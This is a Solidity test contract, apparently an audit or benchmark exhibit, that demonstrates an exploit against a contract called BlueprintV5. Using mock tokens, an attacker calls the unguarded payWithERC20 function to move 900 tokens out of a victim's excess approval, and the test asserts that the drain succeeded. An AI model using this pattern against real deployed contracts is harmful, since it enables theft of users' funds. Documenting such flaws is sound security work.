// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_260_L07_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_extra_approval", 1);

        address victim = address(0xBEEF);
        address attacker = address(0xCAFE);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // Admin enables the payment token and sets the agent creation cost.
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);

        // Victim funds wallet and approves BlueprintV5 with an allowance
        // exceeding the amount needed for normal agent creation.
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 1000e18);

        // Attacker drains the victim via the public, unguarded payWithERC20.
        uint256 victimBefore = mockToken.balanceOf(victim);
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 900e18, victim, attacker);
        uint256 victimAfter = mockToken.balanceOf(victim);

        assertEq(victimBefore - victimAfter, 900e18, "victim not drained");
        assertEq(mockToken.balanceOf(attacker), 900e18, "attacker not enriched");
    }
}
